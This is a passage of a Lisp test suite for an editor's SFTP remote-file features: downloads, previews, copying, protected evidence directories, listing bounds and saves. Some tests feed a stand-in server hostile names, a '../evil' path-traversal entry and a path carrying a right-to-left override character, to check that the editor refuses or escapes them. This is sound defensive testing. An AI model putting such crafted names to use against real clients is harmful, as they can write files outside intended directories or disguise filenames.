                     (true (probe-file copy) "the copy kept in the cache")
                     (false (tuatara.defaults::cache-directory-in-use-p used) "no longer in use"))))
            (image-forget)
            (kill-remote-buffers))))))

(define-test (remote-files download-stops-and-is-held-to-a-size)
  ;; asked to stop, or past the most asked for, nothing more is read and the connection stays good
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((path (concatenate 'string (namestring dir) "big.txt"))
              (copy (merge-pathnames "copy" dir)))
          (alexandria:write-string-into-file (make-string 100000 :initial-element #\x) path)
          (let ((fd (sb-posix:open (namestring copy) (logior sb-posix:o-creat sb-posix:o-rdwr) #o600)))
            (unwind-protect
                 (progn
                   (fail (let ((tuatara.defaults::*remote-cancel* (list t)))
                           (tuatara.defaults::remote-download "box" path fd))
                       'tuatara.runtime:job-stopped)
                   (is = 0 (sb-posix:stat-size (sb-posix:fstat fd)))
                   (fail (tuatara.defaults::remote-download "box" path fd :most 10) 'error)
                   (is = 0 (sb-posix:stat-size (sb-posix:fstat fd)))
                   (true (tuatara.defaults::remote-attributes "box" path) "the connection still good")
                   (tuatara.defaults::remote-download "box" path fd :most 100000)
                   (is = 100000 (sb-posix:stat-size (sb-posix:fstat fd))))
              (sb-posix:close fd)))
          (tuatara.defaults::close-remote-links)))))

(define-test (remote-files download-stopped-as-it-begins)
  ;; asked to stop just as the first pieces would be asked for: stopped at once, not waiting for an answer never
  ;; asked, the connection taken for lost
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((path (concatenate 'string (namestring dir) "big.txt"))
              (copy (merge-pathnames "copy" dir))
              (looks nil))
          (alexandria:write-string-into-file (make-string 100000 :initial-element #\x) path)
          ;; once the file is open, the first look says go on, every later one stop
          (sb-int:encapsulate 'tuatara.defaults::sftp-arrival-opened 'counted
                              (lambda (function &rest arguments)
                                (multiple-value-prog1 (apply function arguments) (setf looks 0))))
          (sb-int:encapsulate 'tuatara.defaults::remote-cancelled-p 'counted
                              (lambda (function)
                                (or (funcall function) (and looks (> (incf looks) 1)))))
          (let ((fd (sb-posix:open (namestring copy) (logior sb-posix:o-creat sb-posix:o-rdwr) #o600))
                (tuatara-user:*remote-seconds* 4)
                (start (get-internal-real-time)))
            (unwind-protect
                 (let ((ended (handler-case (progn (tuatara.defaults::remote-download "box" path fd) :read)
                                (tuatara.runtime:job-stopped () :stopped)
                                (error (condition) (princ-to-string condition)))))
                   (true (member ended '(:read :stopped)) "~a" ended)
                   (true (< (- (get-internal-real-time) start) (* 2 internal-time-units-per-second))))
              (sb-int:unencapsulate 'tuatara.defaults::remote-cancelled-p 'counted)
              (sb-int:unencapsulate 'tuatara.defaults::sftp-arrival-opened 'counted)
              (sb-posix:close fd)))
          (tuatara.defaults::close-remote-links)))))

(define-test (remote-files preview-only-when-asked)
  ;; a list there starts with no preview; P shows the entry's start, its copy gone afterwards; a file larger than
  ;; the most is not fetched, and says so
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (keys (format nil "C-x C-f C-a C-k ~a C-j"
                             (typed-keys (concatenate 'string "/ssh:box:" (string-right-trim "/" there)))))
               (most tuatara-user:*remote-preview-size-limit*))
          (alexandria:write-string-into-file "the-words-within" (concatenate 'string there "alpha.txt"))
          (flet ((previewing () (let ((state tuatara.defaults::*rimu-preview-state*))
                                  (and state (tuatara.defaults::rimu-preview-buffer-entry state))))
                 (preview-text () (tuatara.buffer:buffer-string (tuatara.defaults::rimu-preview-buffer
                                                                 tuatara.defaults::*rimu-preview-state*))))
            (unwind-protect
                 (let ((tuatara-user:*rimu-preview-delay* 0))
                   (let ((f (remote-session keys (list :until #'remote-list-read))))
                     (false (tuatara.defaults::list-preview-p (remote-rimu-buffer)))
                     (false (tuatara.frontend.fake:fake-frame-showing f "the-words-within")))
                   (let ((f (remote-session keys (list :until #'remote-list-read) "P" (list :until #'previewing))))
                     (true (tuatara.defaults::list-preview-p (remote-rimu-buffer)))
                     (true (tuatara.frontend.fake:fake-frame-showing f "the-words-within")))
                   (kill-remote-lists)
                   (setf tuatara-user:*remote-preview-size-limit* 3)
                   (let ((f (remote-session keys (list :until #'remote-list-read) "P" (list :until #'previewing))))
                     (true (search "Too large to preview" (preview-text)))
                     (false (search "Could not read" (preview-text)))
                     (false (tuatara.frontend.fake:fake-frame-showing f "the-words-within")))
                   (setf tuatara-user:*remote-preview-size-limit* most)
                   (kill-remote-lists)
                   (with-evidence-directories ((list (format nil "/ssh:box:~a" there)))
                     (let ((f (remote-session keys (list :until #'remote-list-read) "P" '(:wait 1))))
                       (false (previewing) "a list opened safely has no preview")
                       (true (tuatara.frontend.fake:fake-frame-showing f "No preview here"))
                       (false (tuatara.frontend.fake:fake-frame-showing f "Preview on"))
                       (false (tuatara.frontend.fake:fake-frame-showing f "the-words-within")))))
              (setf tuatara-user:*remote-preview-size-limit* most)
              (tuatara.defaults::rimu-close-preview)
              (kill-remote-lists)))))))

(define-test (remote-files directory-copied-both-ways)
  ;; files and directories copied from there to here, here to there and within the machine, never over a name there;
  ;; a link left out and said; renamed there, a move to another machine refused; a directory there deleted whole
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (with-test-directory (here)
          (let* ((there (namestring dir))
                 (local (namestring here))
                 (remote (concatenate 'string "/ssh:box:" there)))
            (flet ((work (verb from &optional to)
                     (tuatara.defaults::rimu-work verb (cons from to) (list nil)))
                   (failure (function)
                     (handler-case (progn (funcall function) :none) (error (condition) (princ-to-string condition)))))
              (ensure-directories-exist (merge-pathnames "tree/deep/" dir))
              (put-file (merge-pathnames "tree/a.txt" dir) "first")
              (put-file (merge-pathnames "tree/deep/b.txt" dir) "second")
              ;; there to here, a directory whole
              (work :copy (concatenate 'string remote "tree") (concatenate 'string local "tree"))
              (is string= "first" (file-text (merge-pathnames "tree/a.txt" here)))
              (is string= "second" (file-text (merge-pathnames "tree/deep/b.txt" here)))
              ;; from a server not trusted: untrusted here, wherever it is
              (let ((tuatara-user:*untrusted-directories* '()))
                (true (tuatara.defaults::untrusted-path-p (namestring (merge-pathnames "tree/deep/b.txt" here)))))
              (is = #o600
                  (logand #o777 (sb-posix:stat-mode (sb-posix:stat (namestring (merge-pathnames "tree/a.txt" here))))))
              ;; here to there, and never over a file there
              (put-file (merge-pathnames "up.txt" here) "from here")
              (work :copy (concatenate 'string local "up.txt") (concatenate 'string remote "up.txt"))
              (is string= "from here" (file-text (merge-pathnames "up.txt" dir)))
              (put-file (merge-pathnames "up.txt" here) "again")
              (true (search "a file of that name is there"
                            (failure (lambda () (work :copy (concatenate 'string local "up.txt")
                                                      (concatenate 'string remote "up.txt"))))))
              (is string= "from here" (file-text (merge-pathnames "up.txt" dir)))
              ;; within the machine
              (work :copy (concatenate 'string remote "up.txt") (concatenate 'string remote "copied.txt"))
              (is string= "from here" (file-text (merge-pathnames "copied.txt" dir)))
              ;; a link left out, said
              (sb-posix:symlink "a.txt" (namestring (merge-pathnames "tree/link" dir)))
              (true (search "link (a link)"
                            (failure (lambda () (work :copy (concatenate 'string remote "tree")
                                                      (concatenate 'string local "tree2"))))))
              ;; renamed there; a move to here refused
              (work :move (concatenate 'string remote "copied.txt") (concatenate 'string remote "renamed.txt"))
              (true (probe-file (merge-pathnames "renamed.txt" dir)))
              (true (search "within one account on one machine"
                            (failure (lambda () (work :move (concatenate 'string remote "renamed.txt")
                                                      (concatenate 'string local "renamed.txt"))))))
              ;; deleted whole, a trash meaning the same
              (work :trash (concatenate 'string remote "tree/"))
              (false (probe-file (merge-pathnames "tree/a.txt" dir)))
              (false (uiop:directory-exists-p (merge-pathnames "tree/" dir)))))))))

(define-test (remote-files deleted-there-for-good-when-asked)
  ;; D in a list of a directory there asks once, plainly, that it is deleted for good, then deletes it
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)))
          (put-file (merge-pathnames "gone.txt" dir) "x")
          (unwind-protect
               (let ((f (remote-session (visit-keys (concatenate 'string "/ssh:box:" there))
                                        (list :until #'remote-list-read)
                                        "C-s g o n e RET D"
                                        (list :until (lambda ()
                                                       (tuatara.frontend.fake:fake-frame-showing
                                                        (tuatara.command:editor-frontend tuatara.command:*editor*)
                                                        "keeps no trash")))
                                        "y e s RET"
                                        (list :until (lambda () (not (probe-file (merge-pathnames "gone.txt" dir))))))))
                 (true (tuatara.frontend.fake:fake-frame-showing f "for good?"))
                 (true (tuatara.frontend.fake:fake-frame-showing f "A server keeps no trash"))
                 (false (probe-file (merge-pathnames "gone.txt" dir))))
            (kill-remote-lists))))))

(define-test (remote-files evidence-directory-there-kept)
  ;; a directory there named in *evidence-directories* is listed opened safely, and nothing in it is deleted or written
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (remote (concatenate 'string "/ssh:box:" there)))
          (put-file (merge-pathnames "seized.txt" dir) "kept")
          (with-evidence-directories ((list remote))
            (let ((list (tuatara.defaults::remote-rimu-list remote)))
              (unwind-protect
                   (progn
                     (true (tuatara.io:safe-visit-p list))
                     (true (operation-refusal
                            (tuatara.defaults::rimu-start-operation
                             :delete (list (list (concatenate 'string remote "seized.txt"))) list)))
                     (true (operation-refusal
                            (tuatara.defaults::rimu-start-operation
                             :copy (list (cons (namestring (merge-pathnames "ssh.log" dir))
                                               (concatenate 'string remote "new.txt")))
                             list)))
                     (is string= "kept" (file-text (merge-pathnames "seized.txt" dir)))
                     (false (probe-file (merge-pathnames "new.txt" dir))))
                (tuatara.buffer:kill-buffer list))))))))

(define-test (remote-files names-from-the-server-kept-in-their-directory)
  ;; a name a server lists that would lead out of its directory (../x) is refused, nothing copied outside
  (let ((tuatara-user:*remote-seconds* 1))
    (with-stand-in-sftp (dir log :answers (server-octets '(:version 3) '(:attrs 1 4 #o40755) '(:handle 2 "h")
                                                         '(:name 3 1 "../evil" "x" 0) '(:status 4 1 "" "")
                                                         '(:status 5 0 "" "")))
      (with-test-directory (here)
        (let ((said (handler-case (progn (tuatara.defaults::rimu-work :copy (cons "/ssh:box:/directory"
                                                                                  (namestring (merge-pathnames "copy" here)))
                                                                     (list nil))
                                         :none)
                      (error (condition) (princ-to-string condition)))))
          (true (search "a name no entry can have" said) "~a" said)
          (false (probe-file (merge-pathnames "evil" here))))))))

;;; Evidence on a server

(defun rimu-failure (verb from &optional to)
  "What doing VERB to FROM (and TO) as rimu's job does says when it fails, or :NONE."
  (handler-case (progn (tuatara.defaults::rimu-work verb (cons from to) (list nil)) :none)
    (error (condition) (princ-to-string condition))))

(define-test (remote-files evidence-held-in-a-directory-kept)
  ;; a directory there holding an evidence directory is neither deleted nor moved whole
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((remote (concatenate 'string "/ssh:box:" (namestring dir))))
          (ensure-directories-exist (merge-pathnames "case/seized/" dir))
          (put-file (merge-pathnames "case/seized/disk.img" dir) "kept")
          (with-evidence-directories ((list (concatenate 'string remote "case/seized/")))
            (true (search "evidence directory" (rimu-failure :delete (concatenate 'string remote "case"))))
            (true (search "evidence directory" (rimu-failure :move (concatenate 'string remote "case")
                                                          (concatenate 'string remote "moved"))))
            (is string= "kept" (file-text (merge-pathnames "case/seized/disk.img" dir))))))))

(define-test (remote-files evidence-of-a-whole-machine)
  ;; an entry for the root of another machine: nothing there is deleted, moved or written over, by any name
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((remote (concatenate 'string "/ssh:box:" (namestring dir))) (here (merge-pathnames "here.txt" dir)))
          (ensure-directories-exist (merge-pathnames "case/" dir))
          (put-file (merge-pathnames "case/a.txt" dir) "kept")
          (put-file here "mine")
          (dolist (root '("/ssh:box:/" "/ssh:box:/**"))
            (with-evidence-directories ((list root))
              (true (tuatara.defaults::remote-evidence-words "box" (namestring (merge-pathnames "case/a.txt" dir))))
              ;; by its name alone, as a buffer of it is asked of
              (is eq :marked (let ((mark (tuatara.defaults::evidence-mark (concatenate 'string remote "case/a.txt"))))
                               (and mark (tuatara.defaults::place-mark-kind mark)))
                  "~a" root)
              (flet ((refused (said) (true (search "evidence directory" said) "~a: ~a" root said))
                     (there (name) (concatenate 'string remote name)))
                (refused (rimu-failure :delete (there "case/a.txt")))
                (refused (rimu-failure :delete (there "case")))
                (refused (rimu-failure :move (there "case/a.txt") (there "b.txt")))
                (refused (rimu-failure :copy (namestring here) (there "case/b.txt")))
                (refused (rimu-failure :copy (there "case/a.txt") (there "case/b.txt"))))))
          (is equal '("a.txt") (directory-names (merge-pathnames "case/" dir)))
          (is string= "kept" (file-text (merge-pathnames "case/a.txt" dir)))))))

(define-test (remote-files evidence-told-by-machine-and-real-path)
  ;; an evidence directory there is told under any name of its machine, as written and where it really is, by a
  ;; visit and by a list of it alike
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log :machine "evidence.lan")
        (let ((there (namestring dir)))
          (ensure-directories-exist (merge-pathnames "seized/" dir))
          (put-file (merge-pathnames "seized/a.txt" dir) "kept")
          (sb-posix:symlink (concatenate 'string there "seized") (concatenate 'string there "door"))
          (with-evidence-directories ((list (format nil "/ssh:ev-alias:~aseized/" there)))
            (true (tuatara.defaults::remote-evidence-words "ev-host" (concatenate 'string there "seized/a.txt"))
                  "named under another name of the machine")
            (true (tuatara.defaults::remote-evidence-words "ev-host" (concatenate 'string there "door/a.txt"))
                  "reached through a link to it")
            (false (tuatara.defaults::remote-evidence-words "ev-host" (concatenate 'string there "ssh.log")))
            (unwind-protect
                 (progn (remote-session (visit-keys (format nil "/ssh:ev-host:~aseized/" there))
                                        (list :until #'remote-list-read))
                        (true (tuatara.io:safe-visit-p (remote-rimu-buffer)) "its list opened safely"))
              (kill-remote-lists)))
          (with-evidence-directories ((list (format nil "/ssh:ev-host:~adoor/" there)))
            (true (tuatara.defaults::remote-evidence-words "ev-host" (concatenate 'string there "seized/a.txt"))
                  "named by a link that leads to it"))))))

(define-test (remote-files directory-not-copied-into-itself)
  ;; a directory there is not copied into itself, under another name of its machine either
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log :machine "copies.lan")
        (let ((there (namestring dir)))
          (ensure-directories-exist (merge-pathnames "tree/" dir))
          (put-file (merge-pathnames "tree/a.txt" dir) "a")
          (true (search "into itself" (rimu-failure :copy (format nil "/ssh:copy-a:~atree" there)
                                                    (format nil "/ssh:copy-b:~atree/inner" there))))
          (false (uiop:directory-exists-p (merge-pathnames "tree/inner/" dir)))))))

;;; Bounds on what a server says, and its directories read for a question

(defun calls-of (name function)
  "How many times the function NAME is called, on any thread, while FUNCTION runs."
  (let ((count (list 0)))
    (sb-int:encapsulate name 'counted (lambda (inner &rest arguments)
                                        (sb-ext:atomic-incf (car count))
                                        (apply inner arguments)))
    (unwind-protect (funcall function)
      (sb-int:unencapsulate name 'counted))
    (car count)))

(define-test (remote-files shortest-names-taken)
  ;; the answer of fewest octets a server gives for a name, that of the root, is taken
  (let ((tuatara-user:*remote-seconds* 1))
    (with-stand-in-sftp (dir log :answers (server-octets '(:version 3) '(:name 1 1 "/" "" 0)))
      (is string= "/" (tuatara.defaults::remote-real-path "box" "/")))))

(define-test (remote-files names-from-the-server-cleaned)
  ;; where a path leads is refused, and where a link leads shown escaped, when it would not show as it is; a
  ;; name holding NUL is no entry's
  (false (tuatara.io:entry-name-p (format nil "a~cb" (code-char 0))))
  (let ((tuatara-user:*remote-seconds* 1))
    (with-stand-in-sftp (dir log :answers (server-octets '(:version 3)
                                                         (list :name 1 1 (format nil "/evil~cname" (code-char #x202E))
                                                               "" 0)))
      (true (search "would not show" (remote-failure (lambda () (tuatara.defaults::remote-real-path "box" "/x")))))))
  (when (sftp-server-program)
    (with-stand-in-sftp (dir log)
      (let ((there (namestring dir)))
        (sb-posix:symlink (format nil "x~cy" (code-char #x202E)) (concatenate 'string there "badlink"))
        (true (search "<202E>" (car (first (tuatara.defaults::remote-link-details "box" there '("badlink"))))))))))

(define-test (remote-files listing-bounded-by-its-names)
  ;; a listing is cut past so many characters of names, as past so many entries
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (dolist (name '("aaaa" "bbbb" "cccc"))
          (put-file (merge-pathnames name dir) "x"))
        (let ((tuatara.defaults::*sftp-most-listed-characters* 10))
          (multiple-value-bind (entries cut) (tuatara.defaults::remote-listing "box" (namestring dir))
            (true cut)
            (true (< (length entries) 3)))))))

(define-test (remote-files listing-keeps-the-entry-at-a-bound)
  ;; the entries that fill the bounds exactly are all listed and the listing is not said to be cut; one more is
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((sub (merge-pathnames "names/" dir)))
          (ensure-directories-exist sub)
          (dolist (name '("aaaa" "bbbb"))
            (put-file (merge-pathnames name sub) "x"))
          (flet ((listed () (tuatara.defaults::remote-listing "box" (namestring sub))))
            (let ((tuatara.defaults::*sftp-most-listed-characters* 8))
              (multiple-value-bind (entries cut) (listed)
                (is = 2 (length entries))
                (false cut)))
            (let ((tuatara.defaults::*sftp-most-listed* 2))
              (multiple-value-bind (entries cut) (listed)
                (is = 2 (length entries))
                (false cut)))
            (put-file (merge-pathnames "cccc" sub) "x")
            (let ((tuatara.defaults::*sftp-most-listed* 2))
              (multiple-value-bind (entries cut) (listed)
                (is = 2 (length entries))
                (true cut))))))))

(define-test (remote-files stretches-read-in-lots-and-stop-when-cancelled)
  ;; stretches larger than a lot of pieces come out whole and in place; cancelled work stops
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((path (concatenate 'string (namestring dir) "big.txt"))
               (size (+ (* 20 tuatara.defaults::+sftp-piece+) 123))
               (text (with-output-to-string (out)
                       (dotimes (i size) (write-char (code-char (+ 97 (mod i 26))) out)))))
          (alexandria:write-string-into-file text path)
          (let ((octets (tuatara.defaults::remote-read-stretches "box" path (list (cons 0 size) (cons 5 9)))))
            (is equal text (sb-ext:octets-to-string (first octets) :external-format :latin-1))
            (is equal (subseq text 5 9) (sb-ext:octets-to-string (second octets) :external-format :latin-1)))
          ;; cancelled while the answers come in: it stops there, not at the end of the stretch
          (let ((cancel (list nil)) (answers 0))
            (sb-int:encapsulate 'tuatara.defaults::sftp-answer 'cancel-midway
                                (lambda (original &rest arguments)
                                  (multiple-value-prog1 (apply original arguments)
                                    (when (= (incf answers) 2) (setf (car cancel) t)))))
            (unwind-protect
                 (fail (let ((tuatara.defaults::*remote-cancel* cancel))
                         (tuatara.defaults::remote-read-stretches "box" path (list (cons 0 size))))
                     'tuatara.runtime:job-stopped)
              (sb-int:unencapsulate 'tuatara.defaults::sftp-answer 'cancel-midway))
            (true (< answers 20) "~d answers read after the cancel" answers))
          (fail (tuatara.defaults::remote-read-stretches "box" path (list (cons 0 (+ size 10)))) 'error)
          (tuatara.defaults::close-remote-links)))))

(define-test (remote-files handles-let-go-after-a-refusal)
  ;; a directory or file opened, then a request about it refused, is closed there before the connection goes on
  (let ((tuatara-user:*remote-seconds* 1)
        (answers (server-octets '(:version 3) '(:handle 1 "h") '(:status 2 3 "" "") '(:status 3 0 "" "")
                                '(:attrs 4 4 #o100644))))
    (with-stand-in-sftp (dir log :answers answers)
      (true (search "permission denied" (remote-failure (lambda () (tuatara.defaults::remote-listing "box" "/x/")))))
      (is = #o100644 (getf (tuatara.defaults::remote-attributes "box" "/y") :permissions)))
    (with-stand-in-sftp (dir log :answers answers)
      (let ((fd (tuatara.io:create-free-file (namestring dir) (constantly "copy"))))
        (unwind-protect
             (true (search "permission denied"
                           (remote-failure (lambda () (tuatara.defaults::remote-download "box" "/x" fd)))))
          (sb-posix:close fd)))
      (is = #o100644 (getf (tuatara.defaults::remote-attributes "box" "/y") :permissions)))))

(define-test (remote-files directory-there-read-once-while-asked)
  ;; the entries of a directory there are read once for a question for a file, not at each key; a path to one
  ;; typed in a buffer reads nothing there
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((directory (concatenate 'string "/ssh:box:" (namestring dir))))
          (is = 1 (calls-of 'tuatara.defaults::remote-listing
                            (lambda ()
                              (tuatara.defaults::directory-candidates directory nil)
                              (tuatara.defaults::directory-candidates directory nil))))
          (let ((tuatara.defaults::*remote-candidates-seconds* 0))
            (is = 0 (calls-of 'tuatara.defaults::remote-listing
                              (lambda ()
                                (run-keys (list "i" (key-string directory) #'wait-for-path-listing)
                                          :file (namestring (put-file (merge-pathnames "typed.txt" dir) ""))
                                          :width 160 :height 12)))))))))

;;; Saving

(define-test (remote-files save-checks-with-a-name-of-its-own)
  ;; the file read again to be compared before a save has a name the save makes: a file there named .check
  ;; keeps its copy here
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) ".check"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "one" file)
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                 "M->" (typed-keys "!") "C-x C-s"
                                 (list :until (lambda () (string= "one!" (file-text file)))))
                 (is string= "one!" (file-text file))
                 (true (probe-file (tuatara.io:native (tuatara.buffer:buffer-file (remote-buffer-of name))))
                       "the copy here kept"))
            (kill-remote-buffers))))))

(define-test (remote-files changed-there-told-before-reading)
  ;; a file changed there in size or time is refused at once, not read again to be compared
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "conf"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "one" file)
          (unwind-protect
               (let ((said (session-messages
                            (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                            ;; changed there meanwhile, and not to be read now
                            (list :until (lambda ()
                                           (alexandria:write-string-into-file "changed elsewhere" file
                                                                              :if-exists :supersede)
                                           (sb-posix:chmod file 0)
                                           t))
                            "M->" (typed-keys "!") "C-x C-s"
                            (list :until (lambda () (search "is not written there" (messages-since-step)))))))
                 (true (search "changed on the server" said))
                 (false (search "permission denied" said)))
            (sb-posix:chmod file #o600)
            (kill-remote-buffers))))))

(define-test (remote-files saves-keep-what-sftp-can)
  ;; a save keeps the permissions of the file there, whatever the server's umask; a file of two names is
  ;; written in place, both names then holding the text, and that is said
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (shared (concatenate 'string there "shared.txt"))
               (linked (concatenate 'string there "linked.txt"))
               (other (concatenate 'string there "other.txt")))
          (alexandria:write-string-into-file "one" shared)
          (sb-posix:chmod shared #o664)
          (alexandria:write-string-into-file "two" linked)
          (sb-posix:link linked other)
          (unwind-protect
               (let ((inode (sb-posix:stat-ino (sb-posix:stat linked))))
                 (remote-session (visit-keys (concatenate 'string "/ssh:box:" shared))
                                 (list :until (lambda () (remote-buffer-of (concatenate 'string "/ssh:box:" shared))))
                                 "M->" (typed-keys "!") "C-x C-s"
                                 (list :until (lambda () (string= "one!" (file-text shared)))))
                 (is = #o664 (logand #o7777 (sb-posix:stat-mode (sb-posix:stat shared))))
                 (remote-session (visit-keys (concatenate 'string "/ssh:box:" linked))
                                 (list :until (lambda () (remote-buffer-of (concatenate 'string "/ssh:box:" linked))))
                                 "M->" (typed-keys "!") "C-x C-s"
                                 (list :until (lambda ()
                                                (search "in place: it has 2 names"
                                                        (tuatara.buffer:buffer-string
                                                         (tuatara.command::messages-buffer))))))
                 (is string= "two!" (file-text other))
                 (is = inode (sb-posix:stat-ino (sb-posix:stat linked)))
                 (true (search "in place: it has 2 names"
                               (tuatara.buffer:buffer-string (tuatara.command::messages-buffer)))))
            (kill-remote-buffers))))))

;;; Second look: other names, accounts, paths not found, deep trees, saves

(define-test (remote-files linked-file-with-evidence-name-not-written)
  ;; a file with another name is not written in place while an evidence directory is named on its machine, as
  ;; that name may be in it
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (linked (concatenate 'string there "linked.txt"))
               (kept (concatenate 'string there "seized/other.txt"))
               (name (concatenate 'string "/ssh:box:" linked)))
          (ensure-directories-exist (merge-pathnames "seized/" dir))
          (alexandria:write-string-into-file "two" linked)
          (sb-posix:link linked kept)
          (with-evidence-directories ((list (format nil "/ssh:box:~aseized/" there)))
            (unwind-protect
                 (progn
                   (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name)))
                                   "M->" (typed-keys "!") "C-x C-s"
                                   (list :until (lambda ()
                                                  (search "is not written there"
                                                          (tuatara.buffer:buffer-string
                                                           (tuatara.command::messages-buffer))))))
                   (is string= "two" (file-text kept))
                   (true (search "may be in an evidence directory"
                                 (tuatara.buffer:buffer-string (tuatara.command::messages-buffer)))))
              (kill-remote-buffers)))))))

(define-test (remote-files evidence-holds-for-every-account)
  ;; an evidence directory named with one account on a machine holds for every account there
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log :machine "accounts.lan")
        (let ((there (namestring dir)))
          (ensure-directories-exist (merge-pathnames "seized/" dir))
          (with-evidence-directories ((list (format nil "/ssh:root@acct-host:~aseized/" there)))
            (true (tuatara.defaults::remote-evidence-words "alice@acct-host"
                                                           (concatenate 'string there "seized/a.txt"))))))))

(define-test (remote-files real-path-unknown-refused)
  ;; where a path leads is asked again until it is had, never kept as not there; a write where it cannot be
  ;; had, on a machine an evidence directory is named on, is refused
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)))
          (false (tuatara.defaults::remote-kept-real-path "box" (concatenate 'string there "later/inner")))
          (ensure-directories-exist (merge-pathnames "later/inner/" dir))
          (is string= (concatenate 'string there "later/inner")
              (tuatara.defaults::remote-kept-real-path "box" (concatenate 'string there "later/inner")))
          (ensure-directories-exist (merge-pathnames "seized/" dir))
          (ensure-directories-exist (merge-pathnames "locked/sub/" dir))
          (put-file (merge-pathnames "local.txt" dir) "x")
          (sb-posix:chmod (concatenate 'string there "locked") 0)
          (unwind-protect
               (with-evidence-directories ((list (format nil "/ssh:box:~aseized/" there)))
                 (true (search "evidence" (rimu-failure :copy (concatenate 'string there "local.txt")
                                                        (format nil "/ssh:box:~alocked/sub/new.txt" there)))))
            (sb-posix:chmod (concatenate 'string there "locked") #o700))))))

(define-test (remote-files deep-or-crowded-directory-not-moved-unlooked)
  ;; a directory whose directories cannot all be looked through for evidence, too deep or listed cut short, is not
  ;; moved whole
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((remote (concatenate 'string "/ssh:box:" (namestring dir))))
          (ensure-directories-exist (merge-pathnames "deep/a/b/c/" dir))
          (dolist (name '("x/" "y/" "z/"))
            (ensure-directories-exist (merge-pathnames (concatenate 'string "wide/" name) dir)))
          (with-evidence-directories ((list "/ssh:box:/no-such-evidence/"))
            (let ((tuatara.defaults::*remote-tree-depth* 2))
              (true (search "directories deep" (rimu-failure :move (concatenate 'string remote "deep")
                                                         (concatenate 'string remote "deep2")))))
            (let ((tuatara.defaults::*sftp-most-listed* 2))
              (true (search "too many entries" (rimu-failure :move (concatenate 'string remote "wide")
                                                             (concatenate 'string remote "wide2"))))))
          (true (uiop:directory-exists-p (merge-pathnames "deep/a/b/c/" dir)))
          (true (uiop:directory-exists-p (merge-pathnames "wide/x/" dir)))))))

(define-test (remote-files evidence-told-again-at-save)
  ;; a directory named evidence after the file was opened keeps the save from writing there
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (file (concatenate 'string there "later/notes.txt"))
               (name (concatenate 'string "/ssh:box:" file)))
          (ensure-directories-exist (merge-pathnames "later/" dir))
          (alexandria:write-string-into-file "one" file)
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (with-evidence-directories ((list (format nil "/ssh:box:~alater/" there)))
                   (remote-session (format nil "C-x b ~a RET M->" (typed-keys "notes.txt")) (typed-keys "!") "C-x C-s"
                                   (list :until (lambda ()
                                                  (search "is not written there"
                                                          (tuatara.buffer:buffer-string
                                                           (tuatara.command::messages-buffer)))))))
                 (is string= "one" (file-text file)))
            (kill-remote-buffers))))))

(define-test (remote-files in-place-save-left-partly-written)
  ;; a file written in place is first found the very file looked at; one left partly written is said so, and
  ;; the next save writes it whole after a yes
  (let ((server (sftp-server-program)) (python (tuatara.io:find-program "python3")))
    (if (not (and server python))
        (skip "no sftp-server or python3 here" (true nil))
        (with-stand-in-sftp (dir log)
          (let* ((there (namestring dir))
                 (linked (concatenate 'string there "linked.txt"))
                 (local (concatenate 'string there "local"))
                 (proxy (put-file (merge-pathnames "proxy.py" dir) *refusing-write-proxy*)))
            (alexandria:write-string-into-file "as it was" linked)
            (sb-posix:link linked (concatenate 'string there "other.txt"))
            (put-file local "new text")
            (flet ((upload (&optional partly)
                     (let ((fd (sb-posix:open local sb-posix:o-rdonly))
                           (like (tuatara.defaults::remote-attributes "box" linked)))
                       (unwind-protect
                            (remote-failure (lambda ()
                                              (tuatara.defaults::remote-upload "box" linked fd 8 :like like
                                                                               :expected (constantly nil)
